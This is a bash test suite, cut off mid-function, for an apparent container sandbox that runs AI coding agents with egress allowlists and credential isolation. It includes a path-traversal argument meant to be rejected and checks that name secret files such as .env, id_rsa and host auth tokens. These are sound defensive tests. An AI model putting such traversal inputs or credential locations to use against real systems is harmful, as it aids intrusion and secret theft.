#!/bin/bash

set -euo pipefail

REPO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
PASS=0
FAIL=0

pass() {
    PASS=$((PASS + 1))
    echo "PASS: $1"
}

fail() {
    FAIL=$((FAIL + 1))
    echo "FAIL: $1" >&2
}

assert_eq() {
    local expected="$1"
    local actual="$2"
    local msg="$3"
    if [ "$expected" = "$actual" ]; then
        pass "$msg"
    else
        fail "$msg (expected '$expected', got '$actual')"
    fi
}

assert_contains() {
    local haystack="$1"
    local needle="$2"
    local msg="$3"
    if grep -Fq -- "$needle" <<< "$haystack"; then
        pass "$msg"
    else
        fail "$msg (missing '$needle')"
    fi
}

assert_not_contains() {
    local haystack="$1"
    local needle="$2"
    local msg="$3"
    if ! grep -Fq -- "$needle" <<< "$haystack"; then
        pass "$msg"
    else
        fail "$msg (unexpectedly found '$needle')"
    fi
}

# 1. Bash syntax check for all shell scripts
for f in "$REPO_DIR/sealock" "$REPO_DIR"/*.sh "$REPO_DIR"/egress/*.sh "$REPO_DIR"/herdr/*.sh "$REPO_DIR"/splash/*.sh "$REPO_DIR"/agents/*.sh "$REPO_DIR"/tests/*.sh "$REPO_DIR"/tools/record-demo/record-demo.sh "$REPO_DIR"/tools/record-demo/sim-runtime; do
    if bash -n "$f"; then
        pass "bash -n $(basename "$f")"
    else
        fail "bash -n $f"
    fi
done

# 2. CLI help, symlink invocation & presets listing
out=$("$REPO_DIR/sealock" --help)
assert_contains "$out" "--allow" "--help documents --allow"
assert_contains "$out" "--auth" "--help documents --auth"
assert_contains "$out" "SEALOCK_NET" "--help documents SEALOCK_NET"
assert_contains "$out" "SEALOCK_ALLOW" "--help documents SEALOCK_ALLOW"
assert_contains "$out" "SEALOCK_AUTH" "--help documents SEALOCK_AUTH"
assert_contains "$out" "--herdr" "--help documents --herdr"
assert_contains "$out" "--no-herdr" "--help documents --no-herdr"
assert_contains "$out" "SEALOCK_HERDR" "--help documents SEALOCK_HERDR"
assert_contains "$out" "antigravity" "--help lists antigravity agent"
assert_contains "$out" "opencode" "--help lists opencode agent"

out=$("$REPO_DIR/sealock" -h)
assert_contains "$out" "Usage:" "-h exits 0 and prints Usage"

presets_out=$("$REPO_DIR/sealock" --list-presets)
assert_contains "$presets_out" "repo1.maven.org" "--list-presets expands maven"
assert_contains "$presets_out" "repo.hex.pm" "--list-presets expands hexpm"
assert_contains "$presets_out" "index.crates.io" "--list-presets expands cargo"
assert_contains "$presets_out" "registry.npmjs.org" "--list-presets expands npm"

tmp_bin=$(mktemp -d)
ln -s "$REPO_DIR/sealock" "$tmp_bin/sealock"
symlink_out=$("$tmp_bin/sealock" --list-presets)
rm -rf "$tmp_bin"
assert_contains "$symlink_out" "repo1.maven.org" "symlinked sealock resolves repo directory"

# 3. CLI error handling & env var precedence
expect_fail() {
    local desc="$1"
    shift
    if "$@" >/dev/null 2>&1; then
        fail "$desc (expected failure, got exit 0)"
    else
        pass "$desc"
    fi
}

expect_fail "rejects -c and -p together" "$REPO_DIR/sealock" -c "echo hi" -p "hello"
expect_fail "rejects --herdr with -c" "$REPO_DIR/sealock" --herdr -c "echo hi"
expect_fail "rejects --herdr with -p" "$REPO_DIR/sealock" --herdr -p "hello"
expect_fail "rejects invalid SEALOCK_HERDR" env SEALOCK_HERDR=bogus "$REPO_DIR/sealock" -c "true"
herdr_env_c_out=$(env SEALOCK_HERDR=1 "$REPO_DIR/sealock" --net none --allow maven -c "true" 2>&1 || true)
assert_contains "$herdr_env_c_out" "require --net restricted" "SEALOCK_HERDR=1 does not conflict with -c"
no_herdr_out=$(env SEALOCK_HERDR=bogus "$REPO_DIR/sealock" --no-herdr --net none --allow maven -c "true" 2>&1 || true)
assert_contains "$no_herdr_out" "require --net restricted" "--no-herdr overrides SEALOCK_HERDR"
herdr_tty_out=$("$REPO_DIR/sealock" --herdr -d "$(mktemp -d)" </dev/null 2>&1 || true)
assert_contains "$herdr_tty_out" "TTY" "--herdr requires an interactive TTY"
expect_fail "rejects unknown option" "$REPO_DIR/sealock" --does-not-exist
expect_fail "rejects positional argument" "$REPO_DIR/sealock" stray-arg
expect_fail "rejects invalid --net mode" "$REPO_DIR/sealock" --net bogus
expect_fail "rejects invalid SEALOCK_NET" env SEALOCK_NET=bogus "$REPO_DIR/sealock" -c "true"
expect_fail "rejects invalid legacy AGENT_NET" env AGENT_NET=bogus "$REPO_DIR/sealock" -c "true"
expect_fail "rejects invalid --auth mode" "$REPO_DIR/sealock" --auth bogus
expect_fail "rejects invalid SEALOCK_AUTH" env SEALOCK_AUTH=bogus "$REPO_DIR/sealock" -c "true"
expect_fail "rejects invalid legacy AGENT_AUTH" env AGENT_AUTH=bogus "$REPO_DIR/sealock" -c "true"
prec_out=$(env SEALOCK_NET=none AGENT_NET=bogus "$REPO_DIR/sealock" --allow maven -c "true" 2>&1 || true)
assert_contains "$prec_out" "require --net restricted" "SEALOCK_NET takes precedence over legacy AGENT_NET"
expect_fail "rejects --allow with --net none" "$REPO_DIR/sealock" --net none --allow maven
expect_fail "rejects --allow with --net unrestricted" "$REPO_DIR/sealock" --net unrestricted --allow maven
expect_fail "rejects unknown agent" "$REPO_DIR/sealock" -a nonexistent
expect_fail "rejects unknown toolchain" "$REPO_DIR/sealock" -t nonexistent
expect_fail "rejects unknown toolchain in list" "$REPO_DIR/sealock" -t java,nonexistent
expect_fail "rejects trailing comma in -t" "$REPO_DIR/sealock" -t java,
expect_fail "rejects leading comma in -t" "$REPO_DIR/sealock" -t ,java
expect_fail "rejects empty segment in -t" "$REPO_DIR/sealock" -t java,,node
expect_fail "rejects empty --toolchain=" "$REPO_DIR/sealock" --toolchain=
expect_fail "rejects path traversal in -t" "$REPO_DIR/sealock" -t ../agents/claude
expect_fail "rejects non-existent directory" "$REPO_DIR/sealock" -d /nonexistent-dir-xyz-12345
expect_fail "rejects URL with scheme in --allow" "$REPO_DIR/sealock" -d "$(mktemp -d)" --allow "https://repo1.maven.org" -c "true"
expect_fail "rejects bare wildcard in --allow" "$REPO_DIR/sealock" -d "$(mktemp -d)" --allow "*" -c "true"
expect_fail "rejects invalid rule in SEALOCK_ALLOW" env SEALOCK_ALLOW="https://bad.example" "$REPO_DIR/sealock" -d "$(mktemp -d)" -c "true"
expect_fail "rejects invalid rule in legacy AGENT_ALLOW" env AGENT_ALLOW="https://bad.example" "$REPO_DIR/sealock" -d "$(mktemp -d)" -c "true"

# 4. Egress preset & allow-file expansion
SCRIPT_DIR="$REPO_DIR"
# shellcheck source=../egress/egress.sh
source "$REPO_DIR/egress/egress.sh"

EGRESS_RESOLVED_RULES=()
egress_add_tokens "maven,hex,custom.example.com:8443,MAVEN"
joined=$(IFS=','; printf '%s' "${EGRESS_RESOLVED_RULES[*]}")
assert_contains "$joined" "repo1.maven.org" "preset maven expanded"
assert_contains "$joined" "repo.hex.pm" "alias preset hex expanded"
assert_contains "$joined" "custom.example.com:8443" "explicit host:port preserved"
# Deduplication check: repo1.maven.org appears once despite maven + MAVEN
count=$(printf '%s\n' "${EGRESS_RESOLVED_RULES[@]}" | grep -cx 'repo1.maven.org')
assert_eq "1" "$count" "egress_add_tokens deduplicates rules"

allow_file=$(mktemp)
trap 'rm -f "$allow_file"' EXIT
cat > "$allow_file" <<'EOF'
# Comment line
pypi
*.internal.example, nexus.example:8081 # inline comment
EOF
EGRESS_RESOLVED_RULES=()
egress_add_allow_file "$allow_file"
joined=$(IFS=','; printf '%s' "${EGRESS_RESOLVED_RULES[*]}")
assert_contains "$joined" "files.pythonhosted.org" "allow-file expands pypi preset"
assert_contains "$joined" "*.internal.example" "allow-file loads wildcard"
assert_contains "$joined" "nexus.example:8081" "allow-file strips inline comments"

# 5. check_sensitive.sh tests
# shellcheck source=../check_sensitive.sh
source "$REPO_DIR/check_sensitive.sh"

tmp_scan=$(mktemp -d)
trap 'rm -rf "$tmp_scan" "$allow_file"' EXIT

touch "$tmp_scan/README.md" "$tmp_scan/.env.example"
mkdir -p "$tmp_scan/_build" "$tmp_scan/node_modules"
touch "$tmp_scan/_build/.env" "$tmp_scan/node_modules/id_rsa"
if check_sensitive_files "$tmp_scan" "codex" </dev/null 2>/dev/null; then
    pass "check_sensitive_files passes clean dir (ignoring .env.example and pruned dirs)"
else
    fail "check_sensitive_files rejected clean dir"
fi

touch "$tmp_scan/.env"
sens_out=$(check_sensitive_files "$tmp_scan" "antigravity" </dev/null 2>&1 || true)
if check_sensitive_files "$tmp_scan" "antigravity" </dev/null >/dev/null 2>&1; then
    fail "check_sensitive_files should fail on .env without TTY"
else
    pass "check_sensitive_files blocks .env without TTY"
fi
assert_contains "$sens_out" "antigravity" "check_sensitive_files mentions actual agent name"
assert_not_contains "$sens_out" "Claude" "check_sensitive_files does not hardcode Claude"

rm "$tmp_scan/.env"
touch "$tmp_scan/prod.tfvars"
if check_sensitive_files "$tmp_scan" "claude" </dev/null >/dev/null 2>&1; then
    fail "check_sensitive_files should detect *.tfvars"
else
    pass "check_sensitive_files detects *.tfvars"
fi

# The scan must not be skipped when the directory is reached through a symlink
ln -s "$tmp_scan" "$tmp_scan.link"
if check_sensitive_files "$tmp_scan.link" "claude" </dev/null >/dev/null 2>&1; then
    fail "check_sensitive_files should scan through a symlinked directory"
else
    pass "check_sensitive_files scans through a symlinked directory"
fi
rm -f "$tmp_scan.link"

# 6. Agent plugin auth-mode isolation tests
fake_home=$(mktemp -d)
trap 'rm -rf "$tmp_scan" "$allow_file" "$fake_home"' EXIT

# Populate fake host dirs with both auth files and sensitive/unrelated data
mkdir -p "$fake_home/.claude/sessions" "$fake_home/.codex/sessions" \
         "$fake_home/.gemini/antigravity-cli/brain" \
         "$fake_home/.config/gcloud" \
         "$fake_home/.config/opencode" \
         "$fake_home/.local/share/opencode"
echo '{"token":"secret"}' > "$fake_home/.claude/.credentials.json"
echo '{"secret":"session"}' > "$fake_home/.claude/sessions/old.json"
echo '{"user":"x"}' > "$fake_home/.claude.json"
echo '{"auth":"secret"}' > "$fake_home/.codex/auth.json"
echo 'history line' > "$fake_home/.codex/history.jsonl"
echo '{"oauth":"secret"}' > "$fake_home/.gemini/oauth_creds.json"
echo '{"theme":"dark"}' > "$fake_home/.gemini/antigravity-cli/settings.json"
echo 'private transcript' > "$fake_home/.gemini/antigravity-cli/brain/secret.md"
echo 'prompt history' > "$fake_home/.gemini/antigravity-cli/history.jsonl"
echo '{"type":"authorized_user"}' > "$fake_home/.config/gcloud/application_default_credentials.json"
echo 'model: gpt-4o' > "$fake_home/.aider.conf.yml"
echo '{"model":"anthropic/claude"}' > "$fake_home/.config/opencode/opencode.json"
echo '{"provider":"secret"}' > "$fake_home/.local/share/opencode/auth.json"
echo 'private db' > "$fake_home/.local/share/opencode/opencode.db"

run_isolated() {
    local desc="$1"
    shift
    local rc=0
    set +e
    (
        set -euo pipefail
        "$@"
    )
    rc=$?
    set -e
    if [ "$rc" -eq 0 ]; then
        pass "$desc"
    else
        fail "$desc"
    fi
}

test_agent_env_mode() {
    local ag="$1"
    export HOME="$fake_home"
    export ANTHROPIC_API_KEY="sk-ant-super-secret"
    export OPENAI_API_KEY="sk-openai-super-secret"
    export GEMINI_API_KEY="gemini-super-secret"
    # shellcheck disable=SC2034
    AGENT_AUTH_MODE="env"
    AGENT_DOCKER_ARGS=()
    AGENT_DEFAULT_HOSTS=()
    TMP_AGENT_DIR=""
    TMP_AGENT_CONFIG=""
    # shellcheck source=/dev/null
    source "$REPO_DIR/agents/${ag}.sh"
    trap agent_cleanup EXIT
    agent_prepare_mounts >/dev/null
    local args_str="${AGENT_DOCKER_ARGS[*]}"
    if grep -Fq "super-secret" <<< "$args_str"; then
        echo "LEAKED_SECRET"
        return 1
    fi
    # Ensure host credentials were NOT copied in env mode
    if [ -n "$TMP_AGENT_DIR" ] && { [ -e "$TMP_AGENT_DIR/.credentials.json" ] || [ -e "$TMP_AGENT_DIR/auth.json" ] || [ -e "$TMP_AGENT_DIR/oauth_creds.json" ]; }; then
        echo "COPIED_HOST_CREDS_IN_ENV_MODE"
        return 1
    fi
    agent_cleanup
    [ -z "$TMP_AGENT_DIR" ] || [ ! -e "$TMP_AGENT_DIR" ]
    [ -z "$TMP_AGENT_CONFIG" ] || [ ! -e "$TMP_AGENT_CONFIG" ]
}

# Verify default env mode NEVER mounts host files and NEVER puts secret values in argv
for ag in claude codex gemini aider antigravity opencode; do
    run_isolated "agent '$ag' env mode forwards keys safely without copying host creds" test_agent_env_mode "$ag"
done

test_gemini_host_mode() {
    export HOME="$fake_home"
    # shellcheck disable=SC2034
    AGENT_AUTH_MODE="host"
    AGENT_DOCKER_ARGS=()
    TMP_AGENT_DIR=""
    # shellcheck source=/dev/null
    source "$REPO_DIR/agents/gemini.sh"
    trap agent_cleanup EXIT
    agent_prepare_mounts >/dev/null
    [ -f "$TMP_AGENT_DIR/oauth_creds.json" ]
    [ ! -e "$TMP_AGENT_DIR/antigravity-cli" ]
    agent_cleanup
    [ ! -e "$TMP_AGENT_DIR" ]
}

# Verify gemini host mode NEVER copies ~/.gemini/antigravity-cli
run_isolated "gemini --auth host copies oauth_creds.json only (excludes antigravity-cli/)" test_gemini_host_mode

test_codex_host_mode() {
    export HOME="$fake_home"
    # shellcheck disable=SC2034
    AGENT_AUTH_MODE="host"
    AGENT_DOCKER_ARGS=()
    TMP_AGENT_DIR=""
    # shellcheck source=/dev/null
    source "$REPO_DIR/agents/codex.sh"
    trap agent_cleanup EXIT
    agent_prepare_mounts >/dev/null
    [ -f "$TMP_AGENT_DIR/auth.json" ]
    [ ! -e "$TMP_AGENT_DIR/history.jsonl" ]
    [ ! -e "$TMP_AGENT_DIR/sessions" ]
    agent_cleanup
    [ ! -e "$TMP_AGENT_DIR" ]
}

# Verify codex host mode copies auth.json only (excludes history.jsonl / sessions)
run_isolated "codex --auth host copies auth.json only (excludes history/sessions)" test_codex_host_mode

test_antigravity_host_mode() {
    export HOME="$fake_home"
    unset GOOGLE_APPLICATION_CREDENTIALS
    # shellcheck disable=SC2034
    AGENT_AUTH_MODE="host"
    AGENT_DOCKER_ARGS=()
    TMP_AGENT_DIR=""
    # shellcheck source=/dev/null
    source "$REPO_DIR/agents/antigravity.sh"
    trap agent_cleanup EXIT
    agent_prepare_mounts >/dev/null
    [ -f "$TMP_AGENT_DIR/settings.json" ]
    [ ! -e "$TMP_AGENT_DIR/brain" ]
    [ ! -e "$TMP_AGENT_DIR/history.jsonl" ]
    [ -n "$TMP_AGY_ADC" ] && [ -f "$TMP_AGY_ADC" ]
    agent_cleanup
    [ ! -e "$TMP_AGENT_DIR" ]
    [ ! -e "$TMP_AGY_ADC" ]
}

# Verify antigravity host mode copies settings.json + ADC only (excludes brain/ and history.jsonl)
run_isolated "antigravity --auth host copies settings.json + ADC only (excludes brain/history)" test_antigravity_host_mode

test_opencode_host_mode() {
    export HOME="$fake_home"
    # shellcheck disable=SC2034
    AGENT_AUTH_MODE="host"
    AGENT_DOCKER_ARGS=()
    TMP_AGENT_DIR=""
    # shellcheck source=/dev/null
    source "$REPO_DIR/agents/opencode.sh"
    trap agent_cleanup EXIT
    agent_prepare_mounts >/dev/null
    [ -f "$TMP_AGENT_DIR/opencode.json" ]
    [ -f "$TMP_AGENT_LOCAL/share/opencode/auth.json" ]
    [ ! -e "$TMP_AGENT_LOCAL/share/opencode/opencode.db" ]
    agent_cleanup
    [ ! -e "$TMP_AGENT_DIR" ]
    [ ! -e "$TMP_AGENT_LOCAL" ]
}

# Verify opencode host mode copies opencode.json + auth.json only (excludes opencode.db)
run_isolated "opencode --auth host copies opencode.json + auth.json only (excludes opencode.db)" test_opencode_host_mode

test_aider_host_narrowing() {
    export HOME="$fake_home"
    unset OPENAI_API_KEY ANTHROPIC_API_KEY DEEPSEEK_API_KEY OPENROUTER_API_KEY \
          GEMINI_API_KEY GROQ_API_KEY MISTRAL_API_KEY COHERE_API_KEY
    export ANTHROPIC_API_KEY="sk-ant-test"
    # shellcheck disable=SC2034
    AGENT_AUTH_MODE="env"
    AGENT_DOCKER_ARGS=()
    AGENT_DEFAULT_HOSTS=()
    TMP_AGENT_CONFIG=""
    # shellcheck source=/dev/null
    source "$REPO_DIR/agents/aider.sh"
    trap agent_cleanup EXIT
    agent_prepare_mounts >/dev/null
    [ "${#AGENT_DEFAULT_HOSTS[@]}" -eq 1 ]
    [ "${AGENT_DEFAULT_HOSTS[0]}" = "api.anthropic.com" ]
    agent_cleanup
}

# Verify aider narrows AGENT_DEFAULT_HOSTS to active API keys
run_isolated "aider narrows AGENT_DEFAULT_HOSTS to active API key provider" test_aider_host_narrowing

# 7. Herdr integration unit tests
# shellcheck source=../herdr/herdr.sh
source "$REPO_DIR/herdr/herdr.sh"

assert_eq "0" "$(herdr_parse_bool "" SEALOCK_HERDR)" "herdr_parse_bool empty -> 0"
assert_eq "0" "$(herdr_parse_bool "false" SEALOCK_HERDR)" "herdr_parse_bool false -> 0"
assert_eq "1" "$(herdr_parse_bool "1" SEALOCK_HERDR)" "herdr_parse_bool 1 -> 1"
assert_eq "1" "$(herdr_parse_bool "TRUE" SEALOCK_HERDR)" "herdr_parse_bool TRUE -> 1"
expect_fail "herdr_parse_bool rejects bogus" herdr_parse_bool "bogus" SEALOCK_HERDR

test_herdr_patch_existing_sections() {
    tmp_src=$(mktemp)
    tmp_dst=$(mktemp)
    trap 'rm -f "${tmp_src:-}" "${tmp_dst:-}"' EXIT
    cat > "$tmp_src" <<'EOF'
onboarding = true

[theme]
name = "tokyo-night"

[terminal] # custom shell
default_shell = "/bin/zsh"
new_cwd = "follow"

[update]
channel = "preview"
version_check = true
manifest_check = true

[keys]
prefix = "ctrl+a"

[[keys.command]]
key = "prefix+alt+g"
type = "popup"
command = "lazygit"

[ui.sound]
enabled = true
EOF
    herdr_patch_host_config "$tmp_src" "$tmp_dst"
    local patched
    patched=$(cat "$tmp_dst")
    grep -Fq 'onboarding = false' <<< "$patched"
    if grep -Fq 'onboarding = true' <<< "$patched"; then return 1; fi
    grep -Fq 'name = "tokyo-night"' <<< "$patched"
    grep -Fq 'prefix = "ctrl+a"' <<< "$patched"
    grep -Fq 'command = "lazygit"' <<< "$patched"
    grep -Fq 'default_shell = "/bin/bash"' <<< "$patched"
    if grep -Fq 'default_shell = "/bin/zsh"' <<< "$patched"; then return 1; fi
    grep -Fq 'version_check = false' <<< "$patched"
    grep -Fq 'manifest_check = false' <<< "$patched"
    if grep -Fq 'version_check = true' <<< "$patched"; then return 1; fi
    grep -Fq 'enabled = false' <<< "$patched"
    if grep -Fq 'enabled = true' <<< "$patched"; then return 1; fi
    [ "$(grep -c '^\[terminal\]' "$tmp_dst")" -eq 1 ]
    [ "$(grep -c '^\[update\]' "$tmp_dst")" -eq 1 ]
    [ "$(grep -c '^\[ui\.sound\]' "$tmp_dst")" -eq 1 ]
}
run_isolated "herdr_patch_host_config preserves theme/keys and applies container overrides" test_herdr_patch_existing_sections

test_herdr_patch_empty_config() {
    tmp_src=$(mktemp)
    tmp_dst=$(mktemp)
    trap 'rm -f "${tmp_src:-}" "${tmp_dst:-}"' EXIT
    herdr_patch_host_config "$tmp_src" "$tmp_dst"
    local patched
    patched=$(cat "$tmp_dst")
    grep -Fq 'onboarding = false' <<< "$patched"
    grep -Fq 'default_shell = "/bin/bash"' <<< "$patched"
    grep -Fq 'version_check = false' <<< "$patched"
    grep -Fq 'manifest_check = false' <<< "$patched"
    grep -Fq 'enabled = false' <<< "$patched"
}
run_isolated "herdr_patch_host_config appends missing sections for empty config" test_herdr_patch_empty_config

test_herdr_mounts_isolation() {
    mkdir -p "$fake_home/.config/herdr"
    cat > "$fake_home/.config/herdr/config.toml" <<'EOF'
[theme]
name = "dracula"
[terminal]
default_shell = "/bin/zsh"
EOF
    echo 'secret ssh machine' > "$fake_home/.config/herdr/machines.toml"

    export HOME="$fake_home"
    export TERM="xterm-ghostty"
    unset COLORTERM

    # env mode: must NOT copy host config, must normalize TERM to xterm-256color
    HERDR_DOCKER_ARGS=()
    TMP_HERDR_CONFIG=""
    herdr_prepare_mounts "env" "/home/node" >/dev/null
    [ -z "$TMP_HERDR_CONFIG" ]
    grep -Fq "TERM=xterm-256color" <<< "${HERDR_DOCKER_ARGS[*]}"
    grep -Fq "COLORTERM=truecolor" <<< "${HERDR_DOCKER_ARGS[*]}"
    grep -Fq "SHELL=/bin/bash" <<< "${HERDR_DOCKER_ARGS[*]}"

    # host mode: must copy & patch ONLY config.toml (never machines.toml)
    HERDR_DOCKER_ARGS=()
    TMP_HERDR_CONFIG=""
    herdr_prepare_mounts "host" "/home/node" >/dev/null
    [ -n "$TMP_HERDR_CONFIG" ] && [ -f "$TMP_HERDR_CONFIG" ]
    grep -Fq 'name = "dracula"' "$TMP_HERDR_CONFIG"
    grep -Fq 'default_shell = "/bin/bash"' "$TMP_HERDR_CONFIG"
    grep -Fq 'version_check = false' "$TMP_HERDR_CONFIG"
    grep -Fq "$TMP_HERDR_CONFIG:/home/node/.config/herdr/config.toml" <<< "${HERDR_DOCKER_ARGS[*]}"
    if grep -Fq "machines.toml" <<< "${HERDR_DOCKER_ARGS[*]}"; then return 1; fi
    herdr_cleanup
    [ -z "$TMP_HERDR_CONFIG" ]
}
run_isolated "herdr_prepare_mounts isolates env vs host mode and normalizes TERM" test_herdr_mounts_isolation

test_agent_cmd_defined() {
    local ag="$1"
    AGENT_CMD=()
    # shellcheck source=/dev/null
    source "$REPO_DIR/agents/${ag}.sh"
    [ "${#AGENT_CMD[@]}" -gt 0 ]
}
for ag in claude codex gemini aider antigravity opencode; do
    run_isolated "agent '$ag' defines non-empty AGENT_CMD" test_agent_cmd_defined "$ag"
done

# 8. install.sh tests (offline via local tarball)
if sh -n "$REPO_DIR/install.sh"; then
    pass "sh -n install.sh"
else
    fail "sh -n install.sh"
fi

if cmp -s "$REPO_DIR/install.sh" "$REPO_DIR/docs/install.sh"; then
    pass "install.sh and docs/install.sh are identical"
else
    fail "install.sh and docs/install.sh diverged"
fi

test_install_sh_end_to_end() {
    tmp_inst=$(mktemp -d)
    trap 'rm -rf "${tmp_inst:-}"' EXIT
    local tarball="$tmp_inst/sealock-test.tar.gz"
    local install_home="$tmp_inst/share/sealock/"
    local bin_dir="$tmp_inst/bin"

    # Build a GitHub-style archive with a single top-level directory
    tar -czf "$tarball" \
        --exclude='.git' \
        --transform='s,^\.,sealock-main,' \
        -C "$REPO_DIR" .

    # Fresh install (also tests trailing slash handling on SEALOCK_HOME)
    SEALOCK_TARBALL_URL="file://$tarball" \
    SEALOCK_HOME="$install_home" \
    SEALOCK_BIN_DIR="$bin_dir" \
        sh "$REPO_DIR/install.sh" >/dev/null

    [ -L "$bin_dir/sealock" ]
    [ -x "$tmp_inst/share/sealock/sealock" ]
    [ -x "$tmp_inst/share/sealock/herdr/launch.sh" ]
    [ -x "$tmp_inst/share/sealock/herdr/agent-helper.sh" ]

    local out
    out=$("$bin_dir/sealock" --list-presets)
    grep -Fq "repo1.maven.org" <<< "$out"

    # Idempotent upgrade over existing installation
    SEALOCK_TARBALL_URL="file://$tarball" \
    SEALOCK_HOME="$tmp_inst/share/sealock" \
    SEALOCK_BIN_DIR="$bin_dir" \
        sh "$REPO_DIR/install.sh" >/dev/null
    out=$("$bin_dir/sealock" --help)
    grep -Fq -- "--herdr" <<< "$out"
}
run_isolated "install.sh installs and upgrades cleanly via tarball" test_install_sh_end_to_end

# 9. Multi-toolchain chaining, sorting, deduping, --no-build & Podman qualification tests
test_multi_toolchain_docker_build_chain() {
    local mock_rt log_file out
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    mock_rt="$tmp_dir/mock-docker"
    log_file="$tmp_dir/calls.log"
    cat > "$mock_rt" <<'EOF'
#!/bin/sh
if [ "${1:-}" = "--version" ]; then
    echo "Docker version 27.0.0"
    exit 0
fi
printf '%s\n' "$*" >> "$MOCK_LOG"
EOF
    chmod +x "$mock_rt"

    # Mixed comma-separated, repeatable, duplicate, whitespace & base -> canonical java+node
    out=$(MOCK_LOG="$log_file" RUNTIME="$mock_rt" \
        "$REPO_DIR/sealock" -a claude -t " node , java " -t java -t base -d "$tmp_dir" --net none -c "true")
    grep -Fq "Starting claude (java+node)" <<< "$out"

    local lines
    lines=$(cat "$log_file")
    [ "$(grep -c '^build ' "$log_file")" -eq 4 ]
    grep -Fq 'build -t sealock-herdr ' <<< "$lines"
    grep -Fq 'build -t sealock-claude --build-arg HERDR_IMAGE=sealock-herdr ' <<< "$lines"
    grep -Fq 'build -t sealock-claude-java --build-arg BASE_IMAGE=sealock-claude -f ' <<< "$lines"
    grep -Fq 'java.Dockerfile' <<< "$lines"
    grep -Fq 'build -t sealock-claude-java-node --build-arg BASE_IMAGE=sealock-claude-java -f ' <<< "$lines"
    grep -Fq 'node.Dockerfile' <<< "$lines"
    grep -Fq -- '--entrypoint sh sealock-claude-java-node -c true' <<< "$lines"

    # --no-build with stacked toolchains skips all builds and runs canonical image
    : > "$log_file"
    out=$(MOCK_LOG="$log_file" RUNTIME="$mock_rt" \
        "$REPO_DIR/sealock" -a codex --toolchain=rust,elixir --no-build -d "$tmp_dir" --net none -c "true")
    grep -Fq "Starting codex (elixir+rust)" <<< "$out"
    [ "$(grep -c '^build ' "$log_file")" -eq 0 ]
    grep -Fq -- '--entrypoint sh sealock-codex-elixir-rust -c true' "$log_file"

    # -t base alone builds only herdr + agent base
    : > "$log_file"
    out=$(MOCK_LOG="$log_file" RUNTIME="$mock_rt" \
        "$REPO_DIR/sealock" -a claude -t base -d "$tmp_dir" --net none -c "true")
    grep -Fq "Starting claude (base)" <<< "$out"
    [ "$(grep -c '^build ' "$log_file")" -eq 2 ]
    grep -Fq -- '--entrypoint sh sealock-claude -c true' "$log_file"
}
run_isolated "multi-toolchain chains builds, sorts/dedupes, and respects --no-build" test_multi_toolchain_docker_build_chain

test_multi_toolchain_podman_qualification() {
    local mock_rt log_file lines
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    mock_rt="$tmp_dir/mock-podman"
    log_file="$tmp_dir/calls.log"
    cat > "$mock_rt" <<'EOF'
#!/bin/sh
if [ "${1:-}" = "--version" ]; then
    echo "podman version 5.0.0"
    exit 0
fi
printf '%s\n' "$*" >> "$MOCK_LOG"
EOF
    chmod +x "$mock_rt"

    MOCK_LOG="$log_file" RUNTIME="$mock_rt" \
        "$REPO_DIR/sealock" -a antigravity -t node -t java -d "$tmp_dir" --net none -c "true" >/dev/null

    lines=$(cat "$log_file")
    [ "$(grep -c '^build ' "$log_file")" -eq 4 ]
    grep -Fq 'build -t sealock-antigravity --build-arg HERDR_IMAGE=localhost/sealock-herdr ' <<< "$lines"
    grep -Fq 'build -t sealock-antigravity-java --build-arg BASE_IMAGE=localhost/sealock-antigravity ' <<< "$lines"
    grep -Fq 'build -t sealock-antigravity-java-node --build-arg BASE_IMAGE=localhost/sealock-antigravity-java ' <<< "$lines"
    grep -Fq -- '--userns=keep-id:uid=1000,gid=1000' <<< "$lines"
    grep -Fq -- '--entrypoint sh sealock-antigravity-java-node -c true' <<< "$lines"
}
run_isolated "multi-toolchain qualifies intermediate BASE_IMAGE refs with localhost/ on Podman" test_multi_toolchain_podman_qualification

# 10. Startup splash: captured build output, --verbose, failure replay & animation
_write_splash_mock_runtime() {
    # Noisy mock runtime: builds print to stdout/stderr, MOCK_FAIL=<image>
    # makes that image's build fail, and the egress proxy lifecycle calls
    # answer as a healthy proxy would.
    cat > "$1" <<'EOF'
#!/bin/sh
case "${1:-}" in
    --version)
        echo "Docker version 27.0.0"
        ;;
    build)
        echo "MOCK_BUILD_OUTPUT for $3"
        echo "MOCK_BUILD_STDERR for $3" >&2
        if [ "${MOCK_FAIL:-}" = "$3" ]; then
            echo "MOCK_BUILD_ERROR in $3" >&2
            exit 17
        fi
        ;;
    logs)
        echo "EGRESS_PROXY_READY"
        if [ -n "${MOCK_BLOCKED:-}" ]; then
            echo "EGRESS_BLOCKED CONNECT b.example:443 reason=not_in_allowlist"
            echo "EGRESS_BLOCKED GET a.example:80 reason=not_in_allowlist"
            echo "EGRESS_BLOCKED GET a.example:80 reason=not_in_allowlist"
        fi
        ;;
    inspect)
        case "$3" in
            *State.Running*) echo "true" ;;
            *) echo "10.89.0.2" ;;
        esac
        ;;
    run)
        echo "MOCK_AGENT_RAN"
        ;;
esac
exit 0
EOF
    chmod +x "$1"
}

test_splash_plain_and_verbose_output() {
    local mock_rt out rc
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    mock_rt="$tmp_dir/mock-docker"
    _write_splash_mock_runtime "$mock_rt"
    mkdir "$tmp_dir/work"
    unset SEALOCK_VERBOSE HTTP_PROXY HTTPS_PROXY http_proxy https_proxy

    # Default without a TTY: stage lines stay, runtime build output is hidden
    out=$(RUNTIME="$mock_rt" "$REPO_DIR/sealock" -a claude -t java -d "$tmp_dir/work" --net none -c true 2>&1)
    grep -Fxq "Building sealock-herdr..." <<< "$out"
    grep -Fxq "Building sealock-claude-java..." <<< "$out"
    grep -Fxq "Outbound egress: none (offline)" <<< "$out"
    grep -Fq "Starting claude (java)" <<< "$out"
    grep -Fxq "MOCK_AGENT_RAN" <<< "$out"
    if grep -Fq "MOCK_BUILD" <<< "$out"; then return 1; fi

    # --verbose / -v / SEALOCK_VERBOSE restore the full runtime output
    out=$(RUNTIME="$mock_rt" "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --net none --verbose -c true 2>&1)
    grep -Fxq "Building sealock-claude..." <<< "$out"
    grep -Fxq "MOCK_BUILD_OUTPUT for sealock-claude" <<< "$out"
    grep -Fxq "MOCK_BUILD_STDERR for sealock-claude" <<< "$out"
